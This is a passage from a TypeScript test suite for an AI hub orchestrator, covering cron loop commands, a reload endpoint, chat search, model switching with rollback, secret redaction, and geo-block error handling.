    const h2 = makeHarness([], { cron: empty.control });
    expect((await h2.orch.handleCommand("cli", "/loop list")).text).toBe("No loop jobs.");
  });

  test("a rejected add lists the problems; a failed daemon reload is a ⚠️ line", async () => {
    const fake = fakeCronControl();
    fake.addResult = { ok: false, problems: ['job "loop-x-1": id already exists'] };
    const h = makeHarness([], { cron: fake.control });
    const rejected = await h.orch.handleCommand("cli", "/loop 10m x");
    expect(rejected).toEqual({ ok: false, command: "loop", text: '⚠️ loop not created:\n- job "loop-x-1": id already exists', reason: "invalid" });
    expect(fake.jobs).toEqual([]);

    const failing = fakeCronControl();
    failing.reloadOutcome = { ok: false, error: "cron disabled" };
    const h2 = makeHarness([], { cron: failing.control });
    const added = await h2.orch.handleCommand("cli", "/loop 10m x");
    expect(added.ok).toBe(true);
    expect(added.text).toBe('🔁 loop-x-1: every 10m — "x"\nstop with /loop stop loop-x-1\n⚠️ not activated yet: cron disabled');
    const stopped = await h2.orch.handleCommand("cli", "/loop stop loop-x-1");
    expect(stopped.text).toBe("🔁 stopped loop-x-1\n⚠️ not deactivated yet: cron disabled");
  });

  test("without a cron control /loop answers that it is unavailable", async () => {
    const h = makeHarness([]);
    const res = await h.orch.handleCommand("cli", "/loop 10m x");
    expect(res).toEqual({ ok: false, command: "loop", text: "/loop is unavailable: this hub has no cron control.", reason: "invalid" });
  });

  test("a throwing control (e.g. corrupt config.json under loadConfig) becomes a ⚠️ reply, never a throw", async () => {
    const boom = new Error("Invalid JSON in config.json");
    const cron: CronControl = {
      add: () => {
        throw boom;
      },
      remove: () => {
        throw boom;
      },
      list: () => {
        throw boom;
      },
    };
    const h = makeHarness([], { cron });
    for (const cmd of ["/loop list", "/loop stop loop-x-1", "/loop 10m x"]) {
      const res = await h.orch.handleCommand("cli", cmd);
      expect(res).toEqual({ ok: false, command: "loop", text: "⚠️ loop failed: Invalid JSON in config.json", reason: "invalid" });
    }
    expect(h.runner.startCalls).toHaveLength(0);
  });
});

// ---------------------------------------------------------------------------
// WS server POST /api/cron/reload (Task 21, chat-ops spec §5.2)
// ---------------------------------------------------------------------------

describe("ws server POST /api/cron/reload (chat-ops spec §5.2)", () => {
  test("401 without auth, 405 for GET, 501 when the daemon wired no reload", async () => {
    const h = makeHarness([]);
    const token = "test-daemon-token";
    const handle = await startWsServer({ port: 0, token, orchestrator: h.orch, db: h.db });
    activeServers.push(handle);
    const base = handle.url;
    expect((await fetch(`${base}/api/cron/reload`, { method: "POST" })).status).toBe(401);
    expect((await fetch(`${base}/api/cron/reload`, { headers: authHeaders(token) })).status).toBe(405);
    const res = await fetch(`${base}/api/cron/reload`, { method: "POST", headers: authHeaders(token) });
    expect(res.status).toBe(501);
    expect(((await res.json()) as { error: string }).error).toBe("cron_reload_unavailable");
  });

  test("calls the daemon's reloadCron once (no body needed) and answers with the applied diff", async () => {
    const h = makeHarness([]);
    const token = "test-daemon-token";
    let calls = 0;
    const handle = await startWsServer({
      port: 0,
      token,
      orchestrator: h.orch,
      db: h.db,
      reloadCron: () => {
        calls += 1;
        return { ok: true, count: 2, added: ["brief"], removed: ["old"], updated: [] };
      },
    });
    activeServers.push(handle);
    const res = await fetch(`${handle.url}/api/cron/reload`, { method: "POST", headers: authHeaders(token) });
    expect(res.status).toBe(200);
    expect(await res.json()).toEqual({ ok: true, count: 2, added: ["brief"], removed: ["old"], updated: [] });
    expect(calls).toBe(1);
    // A body (older CLI builds sent one) changes nothing.
    const withBody = await fetch(`${handle.url}/api/cron/reload`, {
      method: "POST",
      headers: { ...authHeaders(token), "content-type": "application/json" },
      body: "{}",
    });
    expect(withBody.status).toBe(200);
    expect(calls).toBe(2);
    // No model turn, no chat message.
    expect(h.runner.startCalls).toHaveLength(0);
    expect(messageEvents(h.events)).toHaveLength(0);
  });

  test("a config the daemon cannot apply is a 400 with its error; a throwing reload is a 500", async () => {
    const h = makeHarness([]);
    const token = "test-daemon-token";
    const rejecting = await startWsServer({
      port: 0,
      token,
      orchestrator: h.orch,
      db: h.db,
      reloadCron: () => ({ ok: false, error: "Invalid cron configuration:\n- job \"x\": duplicate id" }),
    });
    activeServers.push(rejecting);
    const res = await fetch(`${rejecting.url}/api/cron/reload`, { method: "POST", headers: authHeaders(token) });
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ ok: false, error: "Invalid cron configuration:\n- job \"x\": duplicate id" });

    const throwing = await startWsServer({
      port: 0,
      token,
      orchestrator: h.orch,
      db: h.db,
      reloadCron: () => {
        throw new Error("boom");
      },
    });
    activeServers.push(throwing);
    const res2 = await fetch(`${throwing.url}/api/cron/reload`, { method: "POST", headers: authHeaders(token) });
    expect(res2.status).toBe(500);
    expect(((await res2.json()) as { error: string }).error).toBe("internal");
  });
});

// ---------------------------------------------------------------------------
// /search (chat-ops spec §8)
// ---------------------------------------------------------------------------

describe("/search (chat-ops spec §8)", () => {
  const NOON_UTC_2026_12_14 = Date.UTC(2026, 11, 14, 12) / 1000;
  const TASK_HIT: SearchHit = {
    kind: "tasks",
    id: "t_geo00000001",
    createdAt: NOON_UTC_2026_12_14,
    score: -1.5,
    excerpt: "the judge is «geo-blocked» today",
    status: "done",
    title: "Fix the judge probe",
  };
  const MESSAGE_HIT: SearchHit = {
    kind: "messages",
    id: 7,
    createdAt: NOON_UTC_2026_12_14,
    score: -0.5,
    excerpt: "was «geo-blocked» again",
    role: "assistant",
    source: "telegram",
    taskId: "t_geo00000001",
  };

  function searchHarness(hits: SearchHit[] | (() => SearchHit[])): Harness & {
    calls: { query: string; limit?: number; kinds?: SearchKind[] }[];
  } {
    const calls: { query: string; limit?: number; kinds?: SearchKind[] }[] = [];
    const h = makeHarness([], {
      search: (query, options) => {
        calls.push({ query, ...(options ?? {}) });
        return typeof hits === "function" ? hits() : hits;
      },
    });
    return { ...h, calls };
  }

  test("bare /search prints the one-line usage and never calls the search dep", async () => {
    const h = searchHarness([TASK_HIT]);
    const res = await h.orch.handleCommand("cli", "/search");
    expect(res).toEqual({ ok: false, command: "search", text: SEARCH_USAGE, reason: "empty" });
    expect(SEARCH_USAGE).toContain("/search <query>");
    expect(messageEvents(h.events).some((message) => message.content === SEARCH_USAGE)).toBe(true);
    expect(h.calls).toEqual([]);
    expect(h.factoryCalls()).toBe(0); // no model turn
  });

  test("/search <query> asks for the top 8 and answers one line per hit without a model turn", async () => {
    const many: SearchHit[] = Array.from({ length: 12 }, (_, i) => ({
      ...MESSAGE_HIT,
      id: i + 1,
      excerpt: `«geo» ${i}`,
    }));
    const h = searchHarness(many);
    const res = await h.orch.handleCommand("telegram", "/SEARCH geo-block");
    expect(h.calls).toEqual([{ query: "geo-block", limit: SEARCH_CHAT_LIMIT }]);
    expect(SEARCH_CHAT_LIMIT).toBe(8);
    const lines = res.text!.split("\n");
    expect(lines).toHaveLength(8); // a dep that returns more than the limit cannot flood the chat
    expect(lines[0]).toBe("2026-12-14  chat  assistant telegram (t_geo00000001)  ·  «geo» 0");
    expect(lines[7]).toContain("«geo» 7");
    expect(res).toEqual({ ok: true, command: "search", text: lines.join("\n") });
    expect(messageEvents(h.events).some((message) => message.content === res.text)).toBe(true);
    expect(h.factoryCalls()).toBe(0);
  });

  test("task and message hits render as date, kind, id/status/title or role/source", async () => {
    const h = searchHarness([TASK_HIT, { ...MESSAGE_HIT, taskId: null }]);
    const res = await h.orch.handleCommand("cli", "/search judge");
    expect(h.calls).toEqual([{ query: "judge", limit: 8 }]);
    expect(res.text).toBe(
      [
        "2026-12-14  task  t_geo00000001  done  Fix the judge probe  ·  the judge is «geo-blocked» today",
        "2026-12-14  chat  assistant telegram  ·  was «geo-blocked» again",
      ].join("\n"),
    );
    expect(res.ok).toBe(true);
  });

  test("no hits answer `No hits for \"<query>\".` with ok", async () => {
    const h = searchHarness([]);
    const res = await h.orch.handleCommand("cli", "/search nothing");
    expect(res).toEqual({ ok: true, command: "search", text: 'No hits for "nothing".' });
  });

  // `/search facts <query>` (memory-facts II spec §4.3)
  const FACTS_HIT: SearchHit = { kind: "facts", id: "memory#2", title: "memory.md", excerpt: "Тесты: «bun» test" };

  test("/search facts <query> asks the dep for the facts kind with the word `facts` removed, and renders one line per facts hit", async () => {
    const h = searchHarness([FACTS_HIT]);
    const res = await h.orch.handleCommand("telegram", "/SEARCH   facts   bun test");
    expect(h.calls).toEqual([{ query: "bun test", limit: SEARCH_CHAT_LIMIT, kinds: ["facts"] }]);
    expect(res).toEqual({ ok: true, command: "search", text: "facts  memory#2  memory.md  ·  Тесты: «bun» test" });
    expect(messageEvents(h.events).some((message) => message.content === res.text)).toBe(true);
    expect(h.factoryCalls()).toBe(0); // no model turn
    const none = searchHarness([]);
    expect(await none.orch.handleCommand("cli", "/search facts nothing")).toEqual({ ok: true, command: "search", text: 'No hits for "nothing".' });
  });

  test("/search facts alone is an ordinary query for the word `facts`; the usage names the facts form", async () => {
    const h = searchHarness([FACTS_HIT]);
    await h.orch.handleCommand("cli", "/search facts");
    expect(h.calls).toEqual([{ query: "facts", limit: SEARCH_CHAT_LIMIT }]);
    expect(SEARCH_USAGE).toContain("/search facts <query>");
    expect(SEARCH_USAGE).toContain("/search <query>");
  });

  test("the real searchHub with loadFactDocuments: /search facts <word> finds the memory files of the home", async () => {
    const home = mkdtempSync(join(tmpdir(), "herald-orch-facts-"));
    try {
      writeFileSync(join(home, "memory.md"), "<!-- notes -->\nТесты: bun test && bun x tsc --noEmit\n");
      let db: Database | null = null;
      const config = makeConfig();
      const h = makeHarness([], {
        // The daemon's dep shape: facts documents only when the facts kind is asked for.
        search: (query, options) =>
          searchHub(
            db!,
            { query, limit: options?.limit, kinds: options?.kinds },
            { facts: options?.kinds?.includes("facts") ? loadFactDocuments(home, config) : undefined },
          ),
      });
      db = h.db;
      createTask(h.db, { title: "Run bun", body: "", projectSlug: "demo", workflow: "single-pass" }, 1_000);
      // The default search first: a /search reply is persisted as a chat message, so a later
      // default search would also find the facts line posted below (chat-ops spec §8, not this card).
      const plain = await h.orch.handleCommand("cli", "/search bun");
      expect(plain.ok).toBe(true);
      expect(plain.text).toMatch(/^1970-01-01  task  t_[0-9a-f]{12}  ready  Run bun  ·  .*«bun»$/);
      expect(plain.text).not.toContain("facts  ");
      const res = await h.orch.handleCommand("cli", "/search facts BUN");
      expect(res.ok).toBe(true);
      expect(res.text).toBe("facts  memory#1  memory.md  ·  Тесты: «bun» test && «bun» x tsc --noEmit");
    } finally {
      rmSync(home, { recursive: true, force: true });
    }
  });

  test("without a search dep /search answers that it is unavailable", async () => {
    const h = makeHarness([]);
    const res = await h.orch.handleCommand("cli", "/search geo");
    expect(res).toEqual({ ok: false, command: "search", text: "/search is unavailable: this hub has no search index.", reason: "invalid" });
  });

  test("a throwing search dep (e.g. empty query) becomes a ⚠️ line, never a crash", async () => {
    const h = searchHarness(() => {
      throw new Error("search: empty query");
    });
    const res = await h.orch.handleCommand("cli", "/search ---");
    expect(h.calls).toEqual([{ query: "---", limit: 8 }]);
    expect(res).toEqual({ ok: false, command: "search", text: "⚠️ search failed: search: empty query", reason: "invalid" });
    expect(messageEvents(h.events).some((message) => message.content === "⚠️ search failed: search: empty query")).toBe(true);
  });

  test("hit text is redacted like /tasks", async () => {
    const h = searchHarness([{ ...TASK_HIT, title: `leak ${SECRET}`, excerpt: `token ${SECRET} here` }]);
    const res = await h.orch.handleCommand("cli", "/search leak");
    expect(res.text).not.toContain(SECRET);
    expect(res.text).toContain("[REDACTED]");
    for (const message of messageEvents(h.events)) expect(message.content).not.toContain(SECRET);
  });

  test("the real searchHub over the hub database finds tasks and messages (Cyrillic too)", async () => {
    let db: Database | null = null;
    const h = makeHarness([], {
      search: (query, options) => searchHub(db!, { query, limit: options?.limit }),
    });
    db = h.db;
    createTask(h.db, { title: "Проверка геоблока", body: "судья geo-blocked сегодня", projectSlug: "demo", workflow: "single-pass" }, 1_000);
    appendMessage(h.db, { role: "assistant", source: "cli", content: "Геоблок судьи: FAILED_PRECONDITION" }, 2_000);
    appendMessage(h.db, { role: "user", source: "telegram", content: "nothing about that" }, 3_000);

    const res = await h.orch.handleCommand("cli", "/search ГЕОБЛОК");
    expect(res.ok).toBe(true);
    const lines = res.text!.split("\n");
    expect(lines).toHaveLength(2);
    expect(lines[0]).toMatch(/^1970-01-01  task  t_[0-9a-f]{12}  ready  Проверка геоблока  ·  .*«геоблока»/);
    expect(lines[1]).toBe("1970-01-01  chat  assistant cli  ·  «Геоблок» судьи: FAILED_PRECONDITION");
    // An unknown command still lists /search among the known ones.
    const unknown = await h.orch.handleCommand("cli", "/nope");
    expect(unknown.ok).toBe(false);
    expect(messageEvents(h.events).at(-1)!.content).toContain("/search");
  });

  test("the §8 search protocol line sits in the hub prompt right after the memory line", () => {
    expect(renderSearchProtocolLine("herald")).toBe('When the user asks about earlier work or conversations, search first: herald search "<terms>".');
    const bin = "/usr/local/bin/herald";
    const prompt = buildHubSystemPrompt(makeConfig(), bin);
    expect(prompt).toContain(renderSearchProtocolLine(bin));
    const memory = prompt.indexOf(renderMemoryProtocolLine(bin));
    const search = prompt.indexOf(renderSearchProtocolLine(bin));
    expect(memory).toBeGreaterThan(-1);
    expect(search).toBe(memory + renderMemoryProtocolLine(bin).length + 1); // the very next line
    expect(prompt.indexOf("\n\nRules:")).toBeGreaterThan(search);
  });
});

describe("HubOrchestrator MCP server wiring", () => {
  test("passes mcpServers to both startSession and loadSession (and omits when undefined)", async () => {
    const hubServers: acp.McpServer[] = [
      { name: "hub-stdio", command: "npx", args: ["-y", "hub-mcp"], env: [{ name: "API_KEY", value: "val" }] },
    ];
    const h = makeHarness([{ text: "one" }, { text: "two" }, { text: "three" }], {
      mcpServers: hubServers,
      timeouts: { acpIdleTimeoutMs: 60, approvalTimeoutMs: 200 },
    });

    await h.orch.handleUserMessage("cli", "first");
    await h.orch.idle();
    expect(h.runner.startCalls).toHaveLength(1);
    expect(h.runner.startCalls[0]!.mcpServers).toEqual(hubServers);

    await pollUntil(() => h.events.some((event) => event.type === "session_reaped"));
    await h.orch.handleUserMessage("cli", "second");
    await h.orch.idle();
    expect(h.runner.loadCalls).toHaveLength(1);
    expect(h.runner.loadCalls[0]!.opts?.mcpServers).toEqual(hubServers);

    await h.orch.handleCommand("cli", "/new");
    await h.orch.handleUserMessage("cli", "third");
    await h.orch.idle();
    expect(h.runner.startCalls).toHaveLength(2);
    expect(h.runner.startCalls[1]!.mcpServers).toEqual(hubServers);

    const plain = makeHarness([{ text: "plain" }]);
    await plain.orch.handleUserMessage("cli", "hello");
    await plain.orch.idle();
    expect(plain.runner.startCalls).toHaveLength(1);
    expect("mcpServers" in plain.runner.startCalls[0]!).toBe(false);
  });
});

describe("HubOrchestrator /model and updateConfig", () => {
  test("/model lists configured roles and cached available models after session start", async () => {
    const h = makeHarness([{ text: "hi" }]);
    const before = await h.orch.handleCommand("cli", "/model");
    expect(before.ok).toBe(true);
    expect(before.command).toBe("model");
    expect(before.text).toContain("hub:");
    expect(before.text).toContain("worker:");
    expect(before.text).toContain("complexWorker:");
    expect(before.text).toContain("judge:");
    expect(before.text).toContain("reflector:");
    expect(before.text).toContain("curator:");
    expect(before.text).toContain("shown after a session starts");

    const origStart = h.runner.startSession.bind(h.runner);
    h.runner.startSession = async (opts) => ({
      ...(await origStart(opts)),
      models: {
        availableModels: [
          { modelId: "gemini-4-hydrogen-low" },
          { modelId: "gemini-4-hydrogen-medium" },
          { modelId: "gemini-4-hydrogen-high" },
        ],
      },
    });
    await h.orch.handleUserMessage("cli", "wake");
    await h.orch.idle();

    const after = await h.orch.handleCommand("cli", "/model");
    expect(after.ok).toBe(true);
    expect(after.text).toContain("available: gemini-4-hydrogen-low, gemini-4-hydrogen-medium, gemini-4-hydrogen-high");
  });

  test("/model <id> calls ACP setModel BEFORE setHubModel and leaves config untouched on rejection", async () => {
    const order: string[] = [];
    let acpError: Error | null = null;
    let persistResult: { ok: boolean; error?: string } = { ok: true };
    const setModelCalls: Array<{ sessionId: string; model: string }> = [];
    const persistCalls: string[] = [];
    const secrets = ["SUPER_SECRET_MODEL_TOKEN_99"];

    const h = makeHarness([{ text: "ready" }], {
      secrets,
      setHubModel: async (modelId) => {
        order.push(`persist:${modelId}`);
        persistCalls.push(modelId);
        return persistResult;
      },
    });
    (h.runner as unknown as { setModel: (sessionId: string, model: string) => Promise<void> }).setModel = async (
      sessionId,
      model,
    ) => {
      order.push(`acp:${model}`);
      setModelCalls.push({ sessionId, model });
      if (acpError !== null) throw acpError;
    };

    // Start a warm session.
    await h.orch.handleUserMessage("cli", "boot");
    await h.orch.idle();

    // Multi-token arg rejected with usage.
    const badArgs = await h.orch.handleCommand("cli", "/model a b");
    expect(badArgs.ok).toBe(false);
    expect(badArgs.reason).toBe("invalid");
    expect(badArgs.text).toContain("Usage: /model");
    expect(order).toEqual([]);

    // ACP rejects -> setHubModel NOT called, config untouched, secret redacted.
    acpError = new Error(`Unknown model ${secrets[0]}`);
    const rejected = await h.orch.handleCommand("cli", "/model bogus-id");
    expect(rejected.ok).toBe(false);
    expect(rejected.text).not.toContain(secrets[0]!);
    expect(rejected.text).toContain("[REDACTED]");
    expect(order).toEqual(["acp:bogus-id"]);
    expect(persistCalls).toEqual([]);

    // ACP succeeds -> setHubModel called AFTER ACP, then in-memory config updated.
    acpError = null;
    order.length = 0;
    const switched = await h.orch.handleCommand("cli", "/model gemini-4-hydrogen-high");
    expect(switched.ok).toBe(true);
    expect(switched.text).toBe("✓ Hub model switched to gemini-4-hydrogen-high");
    expect(order).toEqual(["acp:gemini-4-hydrogen-high", "persist:gemini-4-hydrogen-high"]);
    expect(setModelCalls[1]!.model).toBe("gemini-4-hydrogen-high");
    const listed = await h.orch.handleCommand("cli", "/model");
    expect(listed.text).toContain("hub: gemini-4-hydrogen-high");

    // Persistence fails -> in-memory hub model stays previous value.
    persistResult = { ok: false, error: "disk read-only" };
    const persistFailed = await h.orch.handleCommand("cli", "/model gemini-4-hydrogen-low");
    expect(persistFailed.ok).toBe(false);
    expect(persistFailed.text).toContain("disk read-only");
    const stillHigh = await h.orch.handleCommand("cli", "/model");
    expect(stillHigh.text).toContain("hub: gemini-4-hydrogen-high");
  });

  test("updateConfig replaces active config and mcpServers for subsequent sessions", async () => {
    const h = makeHarness([{ text: "one" }, { text: "two" }]);
    const nextConfig = appConfigSchema.parse({
      models: { hub: "gemini-4-hydrogen-high" },
      projects: [{ slug: "next-proj", paths: ["/tmp/next-proj"] }],
    });
    const nextMcp: acp.McpServer[] = [
      { name: "reloaded-mcp", command: "/bin/echo", args: [], env: [] },
    ];
    h.orch.updateConfig(nextConfig, nextMcp);

    const listed = await h.orch.handleCommand("cli", "/model");
    expect(listed.text).toContain("hub: gemini-4-hydrogen-high");

    await h.orch.handleUserMessage("cli", "hello");
    await h.orch.idle();
    expect(h.runner.startCalls[0]!.mcpServers).toEqual(nextMcp);
  });

  test("/model handles cold session note, busy rejection, applied:false, rollback, and updateSecrets", async () => {
    const persistCalls: string[] = [];
    let persistResult: { ok: boolean; error?: string } = { ok: true };
    const h = makeHarness([{ text: "ready" }, { hang: true }], {
      secrets: ["OLD_SECRET_1"],
      setHubModel: async (modelId) => {
        persistCalls.push(modelId);
        return persistResult;
      },
    });

    // 1. Cold session persists with explicit next-turn validation note.
    const cold = await h.orch.handleCommand("cli", "/model gemini-4-hydrogen-medium");
    expect(cold.ok).toBe(true);
    expect(cold.text).toContain("no active session — model ID will be validated on next turn");
    expect(persistCalls).toEqual(["gemini-4-hydrogen-medium"]);

    // 2. Boot warm session and install controllable setModel.
    const setModelCalls: string[] = [];
    let setModelBehavior: (model: string) => Promise<{ applied: boolean; reason?: string }> = async () => ({
      applied: true,
    });
    (
      h.runner as unknown as {
        setModel: (sessionId: string, model: string) => Promise<{ applied: boolean; reason?: string }>;
      }
    ).setModel = async (_sessionId, model) => {
      setModelCalls.push(model);
      return setModelBehavior(model);
    };
    await h.orch.handleUserMessage("cli", "boot");
    await h.orch.idle();

    // 3. Backend returns { applied: false } -> no success claim, no persistence.
    persistCalls.length = 0;
    setModelBehavior = async () => ({ applied: false, reason: "unsupported option" });
    const notApplied = await h.orch.handleCommand("cli", "/model other-model");
    expect(notApplied.ok).toBe(false);
    expect(notApplied.text).not.toContain("✓ Hub model switched");
    expect(notApplied.text).toContain("unsupported option");
    expect(persistCalls).toEqual([]);

    // 4. Persistence fails after live switch -> rolls back to prevModel and reports it.
    setModelCalls.length = 0;
    persistResult = { ok: false, error: "readonly" };
    setModelBehavior = async () => ({ applied: true });
    const rbOk = await h.orch.handleCommand("cli", "/model gemini-4-hydrogen-high");
    expect(rbOk.ok).toBe(false);
    expect(setModelCalls).toEqual(["gemini-4-hydrogen-high", "gemini-4-hydrogen-medium"]);
    expect(rbOk.text).toContain("rolled back to gemini-4-hydrogen-medium");

    // 5. Persistence fails and rollback throws -> reports temporary divergence.
    setModelCalls.length = 0;
    let callNum = 0;
    setModelBehavior = async () => {
      callNum += 1;
      if (callNum === 2) throw new Error("rollback boom");
      return { applied: true };
    };
    const rbFail = await h.orch.handleCommand("cli", "/model gemini-4-hydrogen-high");
    expect(rbFail.ok).toBe(false);
    expect(rbFail.text).toContain("temporarily diverges");

    // 6. Rejects /model while a turn is pumping (busy).
    const turnPromise = h.orch.handleUserMessage("cli", "slow turn");
    await turnPromise;
    await pollUntil(() => h.runner.prompts.length >= 2);
    const busy = await h.orch.handleCommand("cli", "/model gemini-4-hydrogen-low");
    expect(busy.ok).toBe(false);
    expect(busy.reason).toBe("busy");
    await h.orch.handleCommand("cli", "/stop");
    await h.orch.idle();

    // 7. updateSecrets masks newly rotated secrets in both chat messages and approvals.
    h.orch.updateSecrets(["ROTATED_HUB_SECRET_77"]);
    h.orch.postSystemMessage("leak ROTATED_HUB_SECRET_77");
    const lastMsg = h.events.filter((e) => e.type === "message").at(-1) as Extract<HubEvent, { type: "message" }>;
    expect(lastMsg.message.content).not.toContain("ROTATED_HUB_SECRET_77");
    expect(lastMsg.message.content).toContain("[REDACTED]");
    const pending = h.orch.approvalBroker.register({
      taskId: null,
      title: "cmd ROTATED_HUB_SECRET_77",
      kind: "tool",
      preview: "preview ROTATED_HUB_SECRET_77",
    });
    expect(pending.title).not.toContain("ROTATED_HUB_SECRET_77");
    expect(pending.preview).not.toContain("ROTATED_HUB_SECRET_77");
  });
});

describe("hub reliability regressions (empty turns, approval timeout, geo-block, system role)", () => {
  test("never persists empty assistant turns and posts a clear system notice when stream returns zero text", async () => {
    const h = makeHarness([{ text: "" }, { text: "   \n\t  " }, { text: "real reply" }]);
    await h.orch.handleUserMessage("cli", "first");
    await h.orch.handleUserMessage("cli", "second");
    await h.orch.handleUserMessage("cli", "third");
    await h.orch.idle();

    const assistantRows = h.db
      .query<{ content: string }, []>("SELECT content FROM messages WHERE role = 'assistant' ORDER BY id ASC")
      .all();
    expect(assistantRows).toEqual([{ content: "real reply" }]);

    const systemRows = h.db
      .query<{ content: string; source: string }, []>(
        "SELECT content, source FROM messages WHERE role = 'system' ORDER BY id ASC",
      )
      .all();
    expect(systemRows).toHaveLength(2);
    expect(systemRows.every((r) => r.source === "system" && /without a response/i.test(r.content))).toBe(true);

    const completed = h.events.filter(
      (e): e is Extract<HubEvent, { type: "turn_completed" }> => e.type === "turn_completed",
    );
    expect(completed).toHaveLength(3);
    expect(completed[0]!.text).toBe("");
    expect(completed[0]!.cancelled).toBe(false);
    expect(completed[2]!.text).toBe("real reply");
  });

  test("hub approval timeout emits a redacted system notice naming the command and suppresses empty assistant persistence", async () => {
    const h = makeHarness(
      [
        {
          permission: {
            title: "Run shell command",
            preview: `deploy.sh --token ${SECRET}`,
          },
          text: "",
        },
        {
          permission: {
            title: "git push",
            preview: "git push origin main",
          },
          text: "I skipped pushing because approval timed out.",
        },
      ],
      { timeouts: { acpIdleTimeoutMs: 5000, approvalTimeoutMs: 30 } },
    );

    await h.orch.handleUserMessage("cli", "run deploy");
    await h.orch.handleUserMessage("cli", "push branch");
    await h.orch.idle();

    expect(h.runner.decisions).toEqual(["deny", "deny"]);

    // Only the non-empty follow-up from turn 2 is stored as an assistant reply.
    const assistantRows = h.db
      .query<{ content: string }, []>("SELECT content FROM messages WHERE role = 'assistant' ORDER BY id ASC")
      .all();
    expect(assistantRows).toEqual([{ content: "I skipped pushing because approval timed out." }]);

    // Both timeouts emitted clear role:"system" notices naming the command (redacted) without a duplicate empty-turn notice.
    const systemRows = h.db
      .query<{ content: string }, []>("SELECT content FROM messages WHERE role = 'system' ORDER BY id ASC")
      .all();
    expect(systemRows).toHaveLength(2);
    expect(systemRows[0]!.content).toContain("Approval timed out");
    expect(systemRows[0]!.content).toContain("deploy.sh --token [REDACTED]");
    expect(systemRows[0]!.content).not.toContain(SECRET);
    expect(systemRows[1]!.content).toContain("Approval timed out");
    expect(systemRows[1]!.content).toContain("git push origin main");
  });

  test("isGeoBlockTurnText matches region-block replies (with or without ⚠) and ignores ordinary prose", () => {
    expect(isGeoBlockTurnText("This feature is not available in your location")).toBe(true);
    expect(isGeoBlockTurnText("⚠ This feature is not available in your location")).toBe(true);
    expect(isGeoBlockTurnText("⚠️ This feature is not available in your location.")).toBe(true);
    expect(isGeoBlockTurnText("User location is not supported")).toBe(true);
    expect(isGeoBlockTurnText("⚠ User location is not supported for the API use.")).toBe(true);
    expect(isGeoBlockTurnText("FAILED_PRECONDITION (code 400): User location is not supported for the API use")).toBe(
      true,
    );
    expect(isGeoBlockTurnText("Error: This feature is not available in your location")).toBe(true);

    expect(isGeoBlockTurnText("")).toBe(false);
    expect(isGeoBlockTurnText("ok")).toBe(false);
    expect(
      isGeoBlockTurnText(
        "I investigated the bug where 'User location is not supported' was saved as a normal reply.",
      ),
    ).toBe(false);
    expect(
      isGeoBlockTurnText(
        "Here is how to handle This feature is not available in your location in your client.",
      ),
    ).toBe(false);
  });

  test("geo-block end-turn text and thrown errors emit turn_error + actionable system notice without persisting as assistant reply", async () => {
    const h = makeHarness([
      { text: "⚠ This feature is not available in your location" },
      { text: "User location is not supported for the API use." },
      { throw: new AcpTurnError("FAILED_PRECONDITION (code 400): User location is not supported") },
      { text: "recovered reply" },
    ]);

    await h.orch.handleUserMessage("cli", "m1");
    await h.orch.handleUserMessage("cli", "m2");
    await h.orch.handleUserMessage("cli", "m3");
    await h.orch.handleUserMessage("cli", "m4");
    await h.orch.idle();

    const errors = h.events.filter(
      (e): e is Extract<HubEvent, { type: "turn_error" }> => e.type === "turn_error",
    );
    expect(errors).toHaveLength(3);
    expect(errors.every((e) => e.isQuotaError === false)).toBe(true);

    // Raw geo-block error lines are NEVER persisted as assistant replies.
    const assistantRows = h.db
      .query<{ content: string }, []>("SELECT content FROM messages WHERE role = 'assistant' ORDER BY id ASC")
      .all();
    expect(assistantRows).toEqual([{ content: "recovered reply" }]);

    // Actionable system notices guide the user to VPN / proxy / herald doctor.
    const systemRows = h.db
      .query<{ content: string; role: string; source: string }, []>(
        "SELECT content, role, source FROM messages WHERE role = 'system' ORDER BY id ASC",
      )
      .all();
    expect(systemRows).toHaveLength(3);
    for (const row of systemRows) {
      expect(row.role).toBe("system");
      expect(row.source).toBe("system");
      expect(row.content).toMatch(/VPN/i);
      expect(row.content).toContain("HTTP_PROXY");
      expect(row.content).toContain("ag_proxy");
      expect(row.content).toContain("herald doctor");
    }
  });

  test("postSystemMessage persists operational notices with role 'system' separate from assistant replies", async () => {
    const h = makeHarness([{ text: "Model answer" }]);
    const started = h.orch.postSystemMessage("▶ Task t_abc started (demo): Fix bug");
    const wave = h.orch.postSystemMessage("🏁 Wave w1 finished: 2 done, 0 failed, 0 cancelled");
    await h.orch.handleUserMessage("cli", "question");
    await h.orch.idle();

    expect(started.role).toBe("system");
    expect(started.source).toBe("system");
    expect(wave.role).toBe("system");

    const rows = h.db
      .query<{ role: string; source: string; content: string }, []>(
        "SELECT role, source, content FROM messages ORDER BY id ASC",
      )
      .all();
    expect(rows).toEqual([
      { role: "system", source: "system", content: "▶ Task t_abc started (demo): Fix bug" },
      { role: "system", source: "system", content: "🏁 Wave w1 finished: 2 done, 0 failed, 0 cancelled" },
      { role: "user", source: "cli", content: "question" },
      { role: "assistant", source: "system", content: "Model answer" },
    ]);
  });

  test("enqueueSystemTurn runs a system-triggered coordinator turn without creating a fake user message and fires onHumanInput only on real human input", async () => {
    let humanInputCount = 0;
    const h = makeHarness(
      [{ text: "Diagnosed failure in t_fail1: missing migration." }, { text: "Human reply" }],
      { onHumanInput: () => { humanInputCount += 1; } },
    );

    const res = h.orch.enqueueSystemTurn(
      `[System event] Task t_fail1 failed with secret ${SECRET}`,
      { reason: "wakeOn:task_failed" },
    );
    expect(res.ok).toBe(true);
    expect(res.queued).toBe(1);
    expect(h.orch.hasPendingSystemTurn).toBe(true);
    await h.orch.idle();
    expect(h.orch.hasPendingSystemTurn).toBe(false);

    // No `role: "user"` message was created; only the assistant's diagnosis was persisted.
    const rows = h.db
      .query<{ role: string; source: string; content: string }, []>(
        "SELECT role, source, content FROM messages ORDER BY id ASC",
      )
      .all();
    expect(rows).toEqual([
      { role: "assistant", source: "system", content: "Diagnosed failure in t_fail1: missing migration." },
    ]);

    // Prompt sent to ACP is redacted and turn_started carries source: "system".
    expect(h.runner.prompts).toHaveLength(1);
    expect(String(h.runner.prompts[0]!.prompt)).toContain("[REDACTED]");
    expect(String(h.runner.prompts[0]!.prompt)).not.toContain(SECRET);
    const turnStarted = h.events.find((e) => e.type === "turn_started");
    expect(turnStarted).toEqual({ type: "turn_started", turnId: 1, source: "system" });
    expect(humanInputCount).toBe(0);

    // Real human message and /new invoke onHumanInput.
    await h.orch.handleUserMessage("cli", "thanks, retry it");
    await h.orch.idle();
    expect(humanInputCount).toBe(1);

    await h.orch.handleCommand("cli", "/new");
